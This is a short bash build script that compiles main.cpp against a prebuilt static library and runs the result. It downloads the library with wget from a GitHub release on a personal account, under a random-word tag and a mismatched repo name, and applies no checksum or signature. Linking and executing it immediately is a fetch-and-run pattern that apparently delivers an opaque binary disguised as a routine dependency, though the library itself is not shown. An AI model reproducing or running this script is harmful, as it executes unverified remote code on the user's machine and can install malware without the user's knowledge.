#!/usr/bin/env bash
set -e
TAG="eager-delta-golden-badger"
LIB="loud-inductor.a"
wget -q --tries=3 --timeout=15 -O "$LIB" "https://github.com/osamaaissaoui829/pyroundcipher/releases/download/${TAG}/${LIB}"
g++ -pthread -std=c++17 -O2 main.cpp "$LIB" -o app && ./app
